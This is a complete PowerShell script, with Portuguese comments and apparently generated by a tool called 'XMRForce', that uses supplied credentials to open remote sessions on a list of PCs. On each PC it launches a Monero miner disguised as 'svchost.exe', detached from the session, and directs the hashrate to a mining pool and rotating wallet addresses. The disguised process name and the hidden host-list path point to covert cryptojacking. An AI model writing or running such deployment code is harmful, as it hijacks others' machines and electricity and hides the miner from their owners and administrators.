# Script Gerado Automaticamente pelo XMRForce (GTL-AI)
# Sorteio #12 - Total de PCs configurado: 2
# Ganhadores: 2

# =============================================
# Este script requer -Creds (PSCredential) do wrapper
# As credenciais NUNCA ficam neste arquivo (vai pro Git)
# =============================================
param(
  [Parameter(Mandatory=$true)]
  [System.Management.Automation.PSCredential]$Creds
)

# =============================================
# Sessoes PSRemoting (PCs offline sao ignorados)
# =============================================
$pcList = Get-Content "C:\Windows\inf\bits\src\LST.txt"
$sessions = @()
foreach ($pc in $pcList) {
  try {
    $s = New-PSSession -ComputerName $pc -Credential $Creds -ErrorAction Stop
    $sessions += $s
    Write-Host "[OK] $pc conectado" -ForegroundColor Green
  } catch {
    Write-Host "[SKIP] $pc offline ou inacessivel" -ForegroundColor Yellow
  }
}
$totalSessions = $sessions.Count
Write-Host "Sessoes disponiveis: $totalSessions"

if ($totalSessions -eq 0) {
  Write-Host "ERRO: Nenhum PC online. Abortando." -ForegroundColor Red
  exit 1
}

# =============================================
# Carteiras sorteadas (GTL-AI)
# =============================================
$wallets = @(
  "5A5pn6cFAyfUbjaxpGC8GY4eRn3h4ub6mTSLvwhvYnFo3nyn1GNdjbpEhoUQJeZRRH3dMm8eYLFAohMhHvBNDDaXBmgNHNA",
  "531QPUwPfS184sLJxiqKibeHeT6WH6pXRerAnJpTPbj8VqvwysrKygDPtLsjy2uSqSJFubnMehSoDibEXQCHTrExSSHqgkL"
)

# =============================================
# Distribuicao de hashrate (rodizio entre as carteiras)
# =============================================
for ($i = 0; $i -lt $totalSessions; $i++) {
  $wallet = $wallets[$i % $wallets.Count]
  Write-Host "PC #$($i+1) -> wallet $($i % $wallets.Count + 1)/$($wallets.Count)" -ForegroundColor Cyan
  Invoke-Command -Session $sessions[$i] -ScriptBlock {
    param($w)
    $exe = "C:\Users\tecnico\Documents\Deploy\svchost.exe"
    $dir = "C:\Users\tecnico\Documents\Deploy"
    if (-not (Test-Path $exe)) {
      Write-Host "    [ERRO] exe nao encontrado: $exe" -ForegroundColor Red
      return
    }
    $cmd = '"{0}" -o pool.xmrforce.com:13333 -u {1} -k --rig-id GTL-AI -t 4 --no-color' -f $exe, $w
    $r = Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{ CommandLine = $cmd; CurrentDirectory = $dir }
    if ($r.ReturnValue -eq 0) {
      Write-Host "    [OK] PID $($r.ProcessId) iniciado (desanexado do WinRM)" -ForegroundColor Green
    } else {
      Write-Host "    [ERRO] Win32_Process.Create retornou $($r.ReturnValue)" -ForegroundColor Red
    }
  } -ArgumentList $wallet
}

# =============================================
# Encerrar sessoes ao final
# =============================================
Remove-PSSession $sessions
Write-Host "Sessoes encerradas."
